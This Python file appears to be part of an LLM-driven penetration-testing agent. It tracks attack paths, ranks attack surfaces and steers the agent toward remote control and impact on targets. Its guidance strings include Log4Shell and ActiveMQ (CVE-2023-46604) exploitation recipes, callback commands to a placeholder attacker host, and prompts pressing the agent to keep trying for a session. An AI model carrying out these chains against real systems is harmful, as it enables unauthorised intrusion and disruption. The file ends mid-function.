from __future__ import annotations

import json
from hashlib import sha1
from typing import Any
from urllib.parse import urlparse

from agent.core.models import ToolOutput
from agent.core.run_state import AttackPathRecord, RunState, ToolObservation


MAX_PATH_ATTEMPTS = 3
MAX_PATH_FAILURES = 3
MAX_REPEATED_TOOL_ATTEMPTS = 2
EXPLOIT_FRAMEWORK_MAX_PATH_ATTEMPTS = 5
EXPLOIT_FRAMEWORK_MAX_PATH_FAILURES = 4
EXPLOIT_FRAMEWORK_MAX_REPEATED_TOOL_ATTEMPTS = 3


PATH_TOOL_FAMILIES: dict[str, str] = {
    "metasploit_check": "exploit_framework",
    "metasploit_exploit": "exploit_framework",
    "metasploit_module_run": "exploit_framework",
    "metasploit_module_options": "exploit_framework",
    "metasploit_session_list": "session_followup",
    "metasploit_session_action": "session_followup",
    "evil_winrm_connect_check": "credential_access",
    "xfreerdp_connect_check": "credential_access",
    "hydra_configured_credential_check": "credential_access",
    "credential_candidate_query": "credential_access",
    "netexec_protocol_enum": "windows_access",
    "smbclient_enum": "windows_access",
    "enum4linux_ng": "windows_access",
    "curl_http_probe": "web_surface",
    "whatweb_fingerprint": "web_surface",
    "httpx_probe": "web_surface",
    "ffuf_content_discovery": "web_surface",
    "gobuster_content_discovery": "web_surface",
    "feroxbuster_content_discovery": "web_surface",
    "nuclei_safe_templates": "vulnerability_validation",
    "nuclei_fingerprint": "vulnerability_validation",
    "searchsploit_lookup": "knowledge_lookup",
    "python_probe_runner": "proof_loop",
    "kali_bash_exec": "proof_loop",
    "kali_bash_status": "proof_loop",
    "target_shell_command": "proof_loop",
}


CONTROL_PROOF_FAILURE_REASONS = {
    "proof_pending",
    "payload_delivered_no_session",
    "payload_delivery_seen",
    "no_session",
    "callback_or_listener_failed",
    "listener_port_conflict",
    "invalid_payload_option",
    "listener_port_busy",
    "local_artifact_path_error",
    "helper_script_error",
    "input_sink_not_found",
    "jndi_lookup_without_payload_fetch",
    "no_payload_fetch_or_callback",
    "payload_fetch_without_command_callback",
    "target_readback_missing",
    "proof_loop_listener_ready",
    "proof_loop_trigger_sent",
    "proof_loop_jndi_lookup_seen",
    "proof_loop_payload_fetch_seen",
}

LOCAL_REPAIR_FAILURE_REASONS = {
    "dependency_missing",
    "file_not_found",
    "invalid_arguments",
    "invalid_dynamic_tool_call_json",
    "script_traceback",
    "shell_syntax_error",
    "timeout_interactive",
    "path_mismatch",
    "local_artifact_path_error",
    "helper_script_error",
    "invalid_payload_option",
    "listener_port_conflict",
    "listener_port_busy",
}


def should_defer_repeated_path(
    state: RunState,
    *,
    tool_id: str,
    arguments: dict[str, Any],
) -> dict[str, Any] | None:
    """Return feedback when a requested call would repeat an exhausted/no-progress path.

    This is a soft runtime guard for the harness, not a fixed workflow. It
    prevents spending turns on the same path/tool/arguments after the observer
    has already recorded no-progress evidence, and gives the LLM a structured
    reason to choose a different tool or materially different parameters.
    """

    proof_attempt = _is_control_proof_attempt(tool_id, arguments)
    if proof_attempt and _is_proof_observation_request(tool_id, arguments):
        return None
    family = _path_family(tool_id)
    if not family:
        return None
    target = _extract_host_from_arguments(arguments) or state.selected_target or state.intent.selected_target or state.intent.target or ""
    service = _service_hint_from_arguments(tool_id, arguments)
    candidates = [
        record
        for record in state.attack_paths
        if record.family == family
        and (not target or not record.target or record.target == target)
        and (not service or not record.service or record.service == service)
    ]
    if not candidates:
        return None
    record = sorted(candidates, key=lambda item: item.last_updated_step, reverse=True)[0]
    arg_fp = _argument_fingerprint(tool_id, arguments)
    repeated_arguments = arg_fp in record.tried_argument_fingerprints
    if proof_attempt and _record_needs_control_proof(record) and not repeated_arguments:
        return None
    if "proof_pending" in record.failure_reasons and _is_proof_observation_request(tool_id, arguments):
        return None
    repeated_tool_no_progress = (
        tool_id == record.last_tool_id
        and record.no_progress_attempts > 0
        and record.repeated_tool_count >= _repeated_tool_attempts_limit(record.family)
    )
    exhausted_repeat = record.status == "exhausted" and (
        repeated_arguments or tool_id in record.blocked_tool_ids or tool_id == record.last_tool_id
    )
    if not (exhausted_repeat or repeated_tool_no_progress):
        return None
    return {
        "type": "attack_path_retry_deferred",
        "path_id": record.id,
        "family": record.family,
        "target": record.target,
        "service": record.service,
        "requested_tool_id": tool_id,
        "status": record.status,
        "attempts": record.attempts,
        "no_progress_attempts": record.no_progress_attempts,
        "remaining_retry_budget": record.remaining_retry_budget,
        "failure_reasons": record.failure_reasons[-4:],
        "candidate_next_paths": record.candidate_next_paths or _candidate_next_paths(record, state),
        "active_alternative_paths": _active_alternative_paths(record, state),
        "exhausted_path_count": len([path for path in state.attack_paths if path.status == "exhausted"]),
        "active_path_count": len([path for path in state.attack_paths if path.status != "exhausted"]),
        "missing_external_facts": record.missing_external_facts or _missing_external_facts(record),
        "guidance": (
            "Do not repeat this tool/path with the same or equivalent parameters. "
            "Choose a different service path, credential candidate, payload/listener/module option, "
            "or try a smaller command proof / callback log check before repeating the same session payload. "
            "Report only if all candidate paths are exhausted."
        ),
    }


def update_attack_paths(state: RunState, output: ToolOutput, observation: ToolObservation) -> None:
    family = _path_family(output.tool_id)
    if not family:
        return
    if _is_runtime_work_order_deferred(observation):
        return
    repair_reason = _local_repair_failure_reason(output, observation)
    if repair_reason:
        _annotate_latest_repairable_path(state, output, observation, repair_reason)
        return
    if family == "proof_loop" and not _proof_loop_relevant_output(output, observation):
        return
    target = _target_for_path(state, output, observation)
    service = _service_for_path(output, observation)
    path_id = _path_id(family, target, service)
    record = _get_or_create_path(state, path_id=path_id, family=family, target=target, service=service)
    signature = _attempt_signature(output, observation)
    argument_fingerprint = _argument_fingerprint(output.tool_id, output.request_arguments)
    is_duplicate = signature in record.tried_signatures
    is_repeated_arguments = bool(argument_fingerprint and argument_fingerprint in record.tried_argument_fingerprints)
    progressed = _observation_progressed(output, observation)
    if is_duplicate or is_repeated_arguments:
        progressed = False

    previous_last_tool = record.last_tool_id
    record.attempts += 1
    record.last_tool_id = output.tool_id
    record.last_status = output.status
    record.last_failure_category = observation.failure_category or ""
    record.last_reason = _failure_reason(output, observation)
    record.last_updated_step = state.step_index
    if record.retry_budget <= 0:
        record.retry_budget = _path_retry_budget(record.family)
    if output.tool_id not in record.tried_tools:
        record.tried_tools.append(output.tool_id)
        record.repeated_tool_count = 1
    elif output.tool_id == previous_last_tool:
        record.repeated_tool_count += 1
    else:
        record.repeated_tool_count = 1
    if signature not in record.tried_signatures:
        record.tried_signatures.append(signature)
    if argument_fingerprint and argument_fingerprint not in record.tried_argument_fingerprints:
        record.tried_argument_fingerprints.append(argument_fingerprint)
    if record.last_reason and record.last_reason not in record.failure_reasons:
        record.failure_reasons.append(record.last_reason)
    evidence = _evidence_line(output, observation)
    if evidence and evidence not in record.evidence:
        record.evidence.append(evidence)

    if progressed:
        record.successful_attempts += 1
        record.no_progress_attempts = 0
        record.remaining_retry_budget = record.retry_budget
        record.status = "active"
    else:
        record.no_progress_attempts += 1
        record.remaining_retry_budget = max(0, record.retry_budget - record.no_progress_attempts)
        if (
            is_duplicate
            or is_repeated_arguments
            or record.no_progress_attempts >= record.retry_budget
            or len(record.failure_reasons) >= _path_failure_budget(record.family)
            or record.repeated_tool_count >= _repeated_tool_attempts_limit(record.family)
        ):
            record.status = "exhausted"
        elif record.status != "exhausted":
            record.status = "active"

    record.next_guidance = _path_guidance(record)
    record.candidate_next_paths = _candidate_next_paths(record, state)
    record.missing_external_facts = _missing_external_facts(record)
    record.blocked_tool_ids = _blocked_tools_for_record(record)


def compact_attack_paths(state: RunState, *, max_items: int = 8) -> list[dict[str, Any]]:
    rows = []
    for record in sorted(state.attack_paths, key=lambda item: item.last_updated_step, reverse=True)[:max_items]:
        rows.append(
            {
                "id": record.id,
                "family": record.family,
                "target": record.target,
                "service": record.service,
                "status": record.status,
                "attempts": record.attempts,
                "successful_attempts": record.successful_attempts,
                "no_progress_attempts": record.no_progress_attempts,
                "retry_budget": record.retry_budget,
                "remaining_retry_budget": record.remaining_retry_budget,
                "repeated_tool_count": record.repeated_tool_count,
                "last_tool_id": record.last_tool_id,
                "last_status": record.last_status,
                "last_failure_category": record.last_failure_category,
                "failure_reasons": record.failure_reasons[-4:],
                "tried_tools": record.tried_tools[-6:],
                "blocked_tool_ids": record.blocked_tool_ids[-6:],
                "next_guidance": record.next_guidance,
                "evidence": record.evidence[-3:],
                "switch_condition": _switch_condition(record),
                "missing_external_facts": record.missing_external_facts or _missing_external_facts(record),
                "candidate_next_paths": record.candidate_next_paths or _candidate_next_paths(record, state),
                "active_alternative_paths": _active_alternative_paths(record, state),
            }
        )
    return rows


def attack_surface_queue(state: RunState, *, max_items: int = 12) -> list[dict[str, Any]]:
    """Return a generic, evidence-derived queue of candidate attack surfaces.

    The queue spans both L2 candidates and L3 attack surfaces.  L2 candidates
    are hypotheses or observed services that still need validation.  L3 attack
    surfaces have structured tool evidence from lookup/check/probe/access
    activity and may be worth driving toward L4 control.  The queue is
    intentionally service-agnostic: it mirrors hypotheses, parser findings,
    path records, and observed services without encoding target-specific
    exploit rules.
    """

    rows: list[dict[str, Any]] = []
    seen: set[str] = set()

    def add(row: dict[str, Any]) -> None:
        key = _surface_key(row)
        if key in seen:
            return
        seen.add(key)
        rows.append(row)

    for hypothesis in reversed(state.hypotheses):
        status = str(hypothesis.status or "hypothesis")
        linked_paths = _linked_attack_paths_for_primary(
            state,
            {"target": hypothesis.target, "service": hypothesis.service},
            max_items=4,
        )
        exhausted = bool(linked_paths) and all(path.get("status") == "exhausted" for path in linked_paths)
        add(
            {
                "source": "hypothesis",
                "id": hypothesis.id,
                "target": hypothesis.target or state.selected_target or state.intent.target or "",
                "service": hypothesis.service,
                "title": hypothesis.title,
                "cve": hypothesis.cve or "",
                "status": "exhausted" if exhausted else status,
                "confidence": _surface_confidence_from_status(status),
                "evidence": hypothesis.evidence[-3:] or ([hypothesis.rationale[:240]] if hypothesis.rationale else []),
                "linked_attack_paths": linked_paths,
                "next_goal": _surface_next_goal(status, exhausted=exhausted, l4=state.summary.l4_control),
                "priority": _surface_priority(source="hypothesis", status=status, linked_paths=linked_paths),
                "stage": _surface_stage(status=status, confidence=_surface_confidence_from_status(status), source="hypothesis"),
                "evidence_level": _surface_evidence_level(status=status, confidence=_surface_confidence_from_status(status)),
            }
        )

    for observation in reversed(state.observations):
        for finding in reversed(observation.parsed_findings):
            row = _surface_candidate_from_finding(state, observation.tool_id, finding)
            if row:
                add(row)
        if len(rows) >= max_items * 2:
            break

    for record in sorted(state.attack_paths, key=lambda item: item.last_updated_step, reverse=True):
        is_control_family = record.family in {
            "exploit_framework",
            "proof_loop",
            "session_followup",
            "windows_access",
            "credential_access",
        }
        record_stage = "l3_attack_surface" if is_control_family else "l2_candidate"
        record_next_goal = "switch_path" if record.status == "exhausted" else (
            "l5_impact" if state.summary.l4_control else ("l4_control" if is_control_family else "form_or_test_hypothesis")
        )
        add(
            {
                "source": "attack_path",
                "id": record.id,
                "target": record.target or state.selected_target or state.intent.target or "",
                "service": record.service,
                "title": f"{record.family} path for {record.service or record.target or 'observed target'}",
                "cve": "",
                "status": record.status,
                "confidence": "path_state",
                "evidence": record.evidence[-2:],
                "linked_attack_paths": [
                    {
                        "id": record.id,
                        "family": record.family,
                        "service": record.service,
                        "status": record.status,
                        "attempts": record.attempts,
                        "remaining_retry_budget": record.remaining_retry_budget,
                        "last_tool_id": record.last_tool_id,
                        "next_guidance": record.next_guidance[:3],
                    }
                ],
                "next_goal": record_next_goal,
                "priority": 45 if record.status != "exhausted" and is_control_family else (18 if record.status != "exhausted" else 10),
                "stage": record_stage,
                "evidence_level": "tested_or_attempted",
            }
        )

    for service in state.services:
        if service.state != "open":
            continue
        add(
            {
                "source": "observed_service",
                "id": f"service:{service.host}:{service.port}/{service.protocol}",
                "target": service.host,
                "service": _service_surface_label(service),
                "title": _service_surface_title(service),
                "cve": "",
                "status": _service_surface_status(state, service),
                "confidence": "observed_surface",
                "evidence": [_service_surface_evidence(service)],
                "linked_attack_paths": _linked_attack_paths_for_primary(
                    state,
                    {"target": service.host, "service": _service_surface_label(service)},
                    max_items=3,
                ),
                "next_goal": "form_or_test_hypothesis",
                "priority": _service_surface_priority(service),
                "stage": "l2_candidate",
                "evidence_level": "observed_service",
            }
        )

    rows = sorted(rows, key=lambda item: int(item.get("priority") or 0), reverse=True)
    return rows[:max_items]


def has_unresolved_attack_surfaces(state: RunState, *, require_l4: bool = True, max_items: int = 24) -> bool:
    if require_l4 and state.summary.l4_control:
        return False
    if require_l4 and not state.summary.l3_validation:
        return False
    for row in attack_surface_queue(state, max_items=max_items):
        status = str(row.get("status") or "").lower()
        next_goal = str(row.get("next_goal") or "")
        stage = str(row.get("stage") or "").lower()
        if status in {"exhausted", "validated_negative", "not_vulnerable", "auth_failed", "credential_invalid"}:
            continue
        if require_l4 and stage != "l3_attack_surface":
            continue
        if next_goal in {"form_or_test_hypothesis", "validate_surface", "l4_control", "l4_control_or_alternate_validation", "switch_path"}:
            return True
    return False


def unresolved_attack_surface_summary(state: RunState, *, max_items: int = 5) -> dict[str, Any]:
    rows = attack_surface_queue(state, max_items=max_items)
    unresolved = [
        row
        for row in rows
        if str(row.get("status") or "").lower()
        not in {"exhausted", "validated_negative", "not_vulnerable", "auth_failed", "credential_invalid"}
    ]
    l3_rows = [row for row in unresolved if _is_l3_attack_surface_row(row)]
    l2_rows = [row for row in unresolved if not _is_l3_attack_surface_row(row)]
    return {
        "type": "unresolved_attack_surfaces",
        "count": len(unresolved),
        "l3_attack_surface_count": len(l3_rows),
        "l2_candidate_count": len(l2_rows),
        "surfaces": unresolved[:max_items],
        "guidance": (
            "Do not conclude L4 is impossible while L3 attack surfaces remain and turn budget remains. "
            "If only L2 candidates remain, validate one first before claiming a control path. Pick a materially "
            "new path, tool, payload/listener option, credential candidate, or LLM-built PoC/script. Report only "
            "when these surfaces are exhausted, blocked by missing external facts, or budget is exhausted."
        ),
    }


def select_primary_control_path(state: RunState, *, max_items: int = 5) -> dict[str, Any]:
    """Return the strongest generic L3->L4 path hint for the planner.

    This is intentionally evidence-driven and service-agnostic: it summarizes
    positive validation/control-adjacent findings already produced by parsers
    and observer state, but it does not encode product-specific exploit logic.
    The LLM remains responsible for choosing tools and constructing PoCs.
    """

    if not state.summary.l3_validation or state.summary.l4_control:
        return {
            "active": False,
            "reason": "No unresolved L3-to-L4 control target is currently active.",
        }

    if isinstance(state.attack_surface_focus, dict) and state.attack_surface_focus:
        focus = state.attack_surface_focus
        primary = {
            "source": str(focus.get("source") or "operator_focus"),
            "tool_id": "",
            "target": str(focus.get("target") or state.selected_target or state.intent.target or ""),
            "service": str(focus.get("service") or ""),
            "hypothesis_id": str(focus.get("id") or ""),
            "cve": str(focus.get("cve") or ""),
            "title": str(focus.get("title") or "Operator-selected attack surface"),
            "status": str(focus.get("status") or "selected"),
            "evidence": list(focus.get("evidence") or [])[:3],
            "confidence": str(focus.get("confidence") or "operator_selected"),
            "next_goal": str(focus.get("next_goal") or "validate_surface"),
            "stage": str(focus.get("stage") or "selected_attack_surface"),
            "evidence_level": str(focus.get("evidence_level") or ""),
        }
        linked_paths = _linked_attack_paths_for_primary(state, primary, max_items=max_items)
        return {
            "active": True,
            "reason": (
                "Operator-selected attack surface is active; keep validation, channel confirmation, and L4/L5 attempts on this focus "
                "until it is exhausted or the operator selects another branch."
            ),
            "primary": primary,
            "linked_paths": linked_paths,
            "candidate_count": 1,
            "control_proof_sequence": _focused_control_proof_sequence(primary, state),
        }

    candidates: list[dict[str, Any]] = []
    for observation in reversed(state.observations):
        for finding in reversed(observation.parsed_findings):
            candidate = _control_candidate_from_finding(state, observation.tool_id, finding)
            if candidate:
                candidates.append(candidate)
        if len(candidates) >= max_items:
            break

    recovery_hint = _exploit_recovery_hint(state)

    if not candidates:
        surfaces = attack_surface_queue(state, max_items=max_items)
        l3_surfaces = [surface for surface in surfaces if _is_l3_attack_surface_row(surface)]
        fallback_surfaces = l3_surfaces or surfaces
        for surface in fallback_surfaces:
            if str(surface.get("status") or "").lower() in {"exhausted", "validated_negative", "not_vulnerable"}:
                continue
            candidates.append(
                {
                    "source": str(surface.get("source") or "attack_surface"),
                    "tool_id": "",
                    "target": str(surface.get("target") or state.selected_target or state.intent.target or ""),
                    "service": str(surface.get("service") or ""),
                    "hypothesis_id": str(surface.get("id") or ""),
                    "cve": str(surface.get("cve") or ""),
                    "title": str(surface.get("title") or "Observed attack surface"),
                    "status": str(surface.get("status") or "candidate"),
                    "evidence": list(surface.get("evidence") or [])[:3],
                    "confidence": str(surface.get("confidence") or "attack_surface"),
                    "next_goal": str(surface.get("next_goal") or "l4_control"),
                    "stage": str(surface.get("stage") or ""),
                    "evidence_level": str(surface.get("evidence_level") or ""),
                }
            )
            if len(candidates) >= max_items:
                break

    primary = candidates[0] if candidates else {}
    linked_paths = _linked_attack_paths_for_primary(state, primary, max_items=max_items)
    return {
        "active": bool(candidates),
        "reason": (
            "L3 attack surfaces exist while L4 feedback-capable control is missing; prioritize L3-tested paths for session/remote-output proof. "
            "If the exploit is blind, prove a command primitive with target-readable proof or OOB callback; in open_mode, that primitive can drive L5 impact even if session control remains missing. Use L2 candidates as alternate paths only after validating them."
            + (f" {recovery_hint}" if recovery_hint else "")
        ),
        "next_phase": "rce_confirmation",
        "primary": primary,
        "alternates": candidates[1:max_items],
        "linked_attack_paths": linked_paths,
        "recovery_hint": recovery_hint,
        "priority_next_tools": _generic_control_priority_tools(state),
        "control_proof_sequence": _focused_control_proof_sequence(primary, state),
        "avoid_until_l4": [
            "broad content discovery not tied to this path",
            "repeating exhausted arguments",
            "final report/report-like artifact before hard L4 evidence",
        ],
        "l4_evidence_rule": (
            "L4 requires a real session, target-returned command output such as whoami/hostname/ipconfig/file read, or a target-readable proof file read back from Kali. "
            "OOB callback for blind RCE proves command_primitive, not feedback-capable L4. Neither positive check, exploit attempt, credential banner, nor local handler lifecycle is L4."
        ),
    }


def _default_control_proof_sequence() -> list[str]:
    return [
        "First try a real control channel or Kali-initiated remote command output for L4: session command, non-interactive exec, whoami/hostname/ipconfig/file read, or equivalent target-returned output.",
        "If the exploit appears blind and stdout is unavailable, prove a command primitive with a target-side proof file/marker that Kali can read, or with a target-source OOB callback/listener.",
        "If an exploit path already triggered but no session arrived, treat that as proof pending, not as path success; switch to command-output/proof-file/OOB primitive validation before another similar session payload.",
        "If a command primitive lands in open_mode, move to impact_validation even when L4 session/control is still false; use the same primitive for before/after impact evidence instead of continuing only session hunting.",
        "If L4 proof lands, move to impact_validation and use the same primitive for before/after impact evidence instead of continuing session hunting.",
    ]


def _focused_control_proof_sequence(primary: dict[str, Any], state: RunState) -> list[str]:
    """Return compact, focus-aware proof guidance for the selected L3 surface.

    These are reference workflows, not hidden exploit automation.  They give the
    LLM concrete evidence stages and locally available helper families when a
    validated surface is already selected and the generic proof loop is stuck.
    """

    text = json.dumps(primary or {}, ensure_ascii=False, sort_keys=True, default=str).lower()
    focus_text = json.dumps(state.attack_surface_focus or {}, ensure_ascii=False, sort_keys=True, default=str).lower()
    combined = f"{text} {focus_text}"
    focused: list[str] = []
    if "cve-2021-44228" in combined or any(token in combined for token in ("log4shell", "log4j", "jndi")):
        focused.extend(
            [
                "For this Log4j/JNDI focus, LDAP/JNDI lookup proves only the input sink. If lookup is seen but no .class fetch or command callback follows, switch to a reliable helper path such as marshalsec LDAPRefServer instead of continuing a hand-written LDAP server.",
                "Use X-Lab-Input as a lab-proven sink when present; query q and scanner-discovered headers such as User-Agent are candidates. If one sink returns HTTP 200 but no LDAP request, keep the listener alive and try X-Lab-Input before repeating framework payloads.",
                "Recipe: kali_bash_exec background=true session_id=log4j-http; background=true session_id=log4j-ldap marshalsec -> http://<lhost>:<http_port>/#Exploit; curl trigger; kali_bash_status both jobs for GET /Exploit.class or /l4-...",
                "Prefer machine-verifiable command primitive payloads such as curl.exe http://<lhost>:<http_port>/l4-%COMPUTERNAME%-%USERNAME%; classify GET /Exploit.class as payload fetch, and GET /l4-... or session output as command proof.",
                "Metasploit Log4Shell scanner/exploit is a material same-focus alternative when it names a working header sink or can open a session. If Metasploit says the payload is incompatible, query options and switch to a compatible Java or cmd/generic payload; do not count that local option error as target failure.",
            ]
        )
    elif "cve-2023-46604" in combined or any(token in combined for token in ("activemq", "openwire", "apachemq", "61616")):
        focused.extend(
            [
                "For this ActiveMQ/OpenWire focus, if framework session payloads do not return a session, pivot to the operator-reviewed OOB command proof path rather than repeating reverse sessions.",
                "Reference OOB proof: python3 /tmp/amq46604_oob.py --rhost <target> --lhost <kali_lhost>. Interpret target GET /poc.xml as XML/config fetch only, and target GET /l4-<COMPUTER>-<USER> as blind command primitive evidence.",
                "If only /poc.xml appears, repair the ProcessBuilder/CMD payload and inspect target logs when available; if /poc.xml never appears, debug service state, OpenWire trigger, and listener reachability.",
                "For L5 after primitive proof, rerun the same helper with an operator-approved --cmd and verify before/after from Kali, for example nmap -p 61616,8161 <target> after stopping ActiveMQ.",
            ]
        )
    if not focused:
        return _default_control_proof_sequence()
    return focused + _default_control_proof_sequence()


def _control_candidate_from_finding(state: RunState, tool_id: str, finding: dict[str, Any]) -> dict[str, Any] | None:
    finding_type = str(finding.get("type") or "")
    status = str(finding.get("status") or "").lower()
    positive = False
    confidence = "evidence_seen"

    if finding_type == "metasploit_check_result" and status == "vulnerable":
        positive = True
        confidence = "positive"
    elif finding_type == "validation_result" and status in {"validated_positive", "confirmed", "vulnerable"}:
        positive = True
        confidence = "positive"
    elif finding_type == "nuclei_result" and str(finding.get("severity") or "").lower() in {"medium", "high", "critical"}:
        positive = True
        confidence = "evidence_seen"
    elif finding_type == "access_check" and bool(finding.get("credential_valid")) and not bool(finding.get("control_evidence")):
        positive = True
        confidence = "control_adjacent"
    elif finding_type == "metasploit_payload_delivery":
        positive = True
        confidence = "proof_pending"
    elif finding_type == "metasploit_command_proof_pending":
        positive = True
        confidence = "proof_pending"

    if not positive:
        return None

    target = ""
    for key in ("target", "host", "matched_at", "url"):
        value = finding.get(key)
        if value:
            target = _extract_host(str(value)) or str(value)
            break
    target = target or state.selected_target or state.intent.selected_target or state.intent.target or ""
    service = str(
        finding.get("service")
        or finding.get("protocol")
        or finding.get("module")
        or finding.get("source")
        or ""
    ).strip()
    evidence = []
    raw = str(finding.get("raw") or "").strip()
    if raw:
        evidence.append(raw[:260])
    for key in ("summary", "description", "module", "template_id", "cve"):
        value = str(finding.get(key) or "").strip()
        if value and value not in evidence:
            evidence.append(value[:260])
    return {
        "source": "finding",
        "tool_id": tool_id,
        "target": target,
        "service": service[:100],
        "module": str(finding.get("module") or ""),
        "payload": str(finding.get("payload") or ""),
        "delivery_url": str(finding.get("delivery_url") or ""),
        "hypothesis_id": str(finding.get("hypothesis_id") or ""),
        "cve": str(finding.get("cve") or _find_cve_from_finding(finding) or ""),
        "title": str(finding.get("title") or finding.get("name") or service or finding_type),
        "status": status or finding_type,
        "evidence": evidence[:3],
        "confidence": confidence,
        "recommended_next_goal": str(finding.get("recommended_next_goal") or ""),
        "followup": str(finding.get("followup") or ""),
    }


def _surface_candidate_from_finding(state: RunState, tool_id: str, finding: dict[str, Any]) -> dict[str, Any] | None:
    finding_type = str(finding.get("type") or "")
    status = str(finding.get("status") or "").lower()
    relevant_types = {
        "metasploit_check_result",
        "metasploit_search_result",
        "metasploit_module_info",
        "metasploit_payload_delivery",
        "metasploit_command_proof_pending",
        "validation_result",
        "nuclei_result",
        "exploitdb_result",
        "web_scan_finding",
        "content_discovery",
        "access_check",
        "windows_enum",
        "http_response",
        "web_fingerprint",
    }
    if finding_type not in relevant_types:
        return None

    target = ""
    for key in ("target", "host", "matched_at", "url"):
        value = finding.get(key)
        if value:
            target = _extract_host(str(value)) or str(value)
            break
    target = target or state.selected_target or state.intent.selected_target or state.intent.target or ""
    service = str(
        finding.get("service")
        or finding.get("protocol")
        or finding.get("source")
        or finding.get("module")
        or ""
    ).strip()
    if not service:
        service = _service_from_url_or_port(finding)

    evidence: list[str] = []
    raw = str(finding.get("raw") or "").strip()
    if raw:
        evidence.append(raw[:240])
    for key in ("summary", "description", "module", "template_id", "name", "title", "url", "path"):
        value = str(finding.get(key) or "").strip()
        if value and value not in evidence:
            evidence.append(value[:240])

    cve = str(finding.get("cve") or _find_cve_from_finding(finding) or "")
    confidence = "observed_surface"
    if finding_type == "metasploit_check_result" and status == "vulnerable":
        confidence = "positive_check"
    elif finding_type == "validation_result" and status in {"validated_positive", "confirmed", "vulnerable"}:
        confidence = "positive_validation"
    elif finding_type == "access_check" and finding.get("credential_valid"):
        confidence = "control_adjacent"
    elif finding_type in {"metasploit_payload_delivery", "metasploit_command_proof_pending"}:
        confidence = "proof_pending"
    elif finding_type in {"metasploit_search_result", "metasploit_module_info", "exploitdb_result"}:
        confidence = "known_exploit_candidate"
    elif finding_type in {"content_discovery", "web_scan_finding", "http_response", "web_fingerprint"}:
        confidence = "surface_signal"

    title = str(finding.get("title") or finding.get("name") or finding.get("module") or finding_type)
    row = {
        "source": f"finding:{tool_id}",
        "id": f"{finding_type}:{tool_id}:{cve or service or target}",
        "target": target,
        "service": _normalize_service_hint(service)[:100],
        "title": title[:180],
        "cve": cve,
        "status": status or _surface_status_from_finding(finding_type, finding),
        "confidence": confidence,
        "evidence": evidence[:3],
        "linked_attack_paths": _linked_attack_paths_for_primary(
            state,
            {"target": target, "service": _normalize_service_hint(service)},
            max_items=4,
        ),
        "next_goal": _surface_next_goal(status or finding_type, exhausted=False, l4=state.summary.l4_control),
        "priority": _surface_priority(source=finding_type, status=status, linked_paths=[]),
        "recommended_next_goal": str(finding.get("recommended_next_goal") or ""),
        "followup": str(finding.get("followup") or ""),
    }
    row["stage"] = _surface_stage(
        status=str(row.get("status") or ""),
        confidence=confidence,
        source=finding_type,
    )
    row["evidence_level"] = _surface_evidence_level(status=str(row.get("status") or ""), confidence=confidence)
    return row


def _linked_attack_paths_for_primary(state: RunState, primary: dict[str, Any], *, max_items: int) -> list[dict[str, Any]]:
    if not primary:
        return []
    service = str(primary.get("service") or "").lower()
    target = str(primary.get("target") or "")
    rows: list[dict[str, Any]] = []
    for record in sorted(state.attack_paths, key=lambda item: item.last_updated_step, reverse=True):
        if target and record.target and record.target != target:
            continue
        if service and record.service and service not in record.service.lower() and record.service.lower() not in service:
            continue
        rows.append(
            {
                "id": record.id,
                "family": record.family,
                "service": record.service,
                "status": record.status,
                "attempts": record.attempts,
                "remaining_retry_budget": record.remaining_retry_budget,
                "last_tool_id": record.last_tool_id,
                "last_reason": record.last_reason,
                "next_guidance": record.next_guidance[:3],
            }
        )
        if len(rows) >= max_items:
            break
    return rows


def _surface_key(row: dict[str, Any]) -> str:
    target = _key_part(row.get("target"))
    service = _normalize_service_hint(str(row.get("service") or "")).lower()
    cve = _key_part(row.get("cve")).upper()
    module = _key_part(row.get("module")).lower()
    title = _key_part(row.get("title")).lower()
    source = _key_part(row.get("source")).lower()
    if target and service and cve:
        raw = f"cve|{target}|{service}|{cve}"
    elif target and service and module:
        raw = f"module|{target}|{service}|{module}"
    elif target and service and title:
        raw = f"title|{target}|{service}|{title}"
    else:
        raw = f"fallback|{target}|{service}|{cve}|{title}|{source}"
    return sha1(raw.encode("utf-8")).hexdigest()[:16]


def _key_part(value: Any) -> str:
    return str(value or "").strip()


def _surface_confidence_from_status(status: str) -> str:
    status = status.lower()
    if status in {"validated", "confirmed", "validated_positive", "vulnerable"}:
        return "positive"
    if status in {"validation_evidence_seen"}:
        return "tested_surface"
    if status in {"attempted", "uncertain"}:
        return "attempted_or_uncertain"
    if status in {"validated_negative", "not_vulnerable", "auth_failed", "credential_invalid"}:
        return "negative_or_blocked"
    return "hypothesis"


def _surface_stage(*, status: str, confidence: str, source: str) -> str:
    status = status.lower()
    confidence = confidence.lower()
    source = source.lower()
    if status in {
        "validation_evidence_seen",
        "validated",
        "confirmed",
        "validated_positive",
        "vulnerable",
        "credential_valid",
    }:
        return "l3_attack_surface"
    if confidence in {"positive", "positive_check", "positive_validation", "tested_surface", "control_adjacent", "proof_pending"}:
        return "l3_attack_surface"
    return "l2_candidate"


def _surface_evidence_level(*, status: str, confidence: str) -> str:
    status = status.lower()
    confidence = confidence.lower()
    if status in {"validated", "confirmed", "validated_positive", "vulnerable"} or confidence in {
        "positive",
        "positive_check",
        "positive_validation",
        "proof_pending",
    }:
        return "positive_or_confirmed"
    if status in {"validation_evidence_seen"} or confidence in {"tested_surface", "control_adjacent"}:
        return "tested_or_attempted"
    return "candidate_only"


def _is_l3_attack_surface_row(row: dict[str, Any]) -> bool:
    return str(row.get("stage") or "").lower() == "l3_attack_surface"


def _surface_next_goal(status: str, *, exhausted: bool, l4: bool) -> str:
    if exhausted:
        return "switch_path"
    status = status.lower()
    if l4:
        return "l5_impact"
    if status in {"validated", "confirmed", "validated_positive", "vulnerable"}:
        return "l4_control"
    if status in {"delivered", "proof_pending"}:
        return "l4_control"
    if status in {"metasploit_payload_delivery", "metasploit_command_proof_pending"}:
        return "l4_control"
    if status in {"validation_evidence_seen"}:
        return "l4_control_or_alternate_validation"
    if status in {"attempted", "uncertain"}:
        return "validate_surface"
    if status in {"validated_negative", "not_vulnerable", "auth_failed", "credential_invalid"}:
        return "switch_path"
    return "validate_surface"


def _surface_priority(*, source: str, status: str, linked_paths: list[dict[str, Any]]) -> int:
    score = 20
    source = source.lower()
    status = status.lower()
    if status in {"validated", "confirmed", "validated_positive", "vulnerable"}:
        score += 70
    elif status in {"validation_evidence_seen"}:
        score += 35
    elif status in {"attempted", "uncertain"}:
        score += 5
    elif status in {"validated_negative", "not_vulnerable", "auth_failed", "credential_invalid"}:
        score -= 20
    if source in {"metasploit_check_result", "validation_result", "nuclei_result"}:
        score += 20
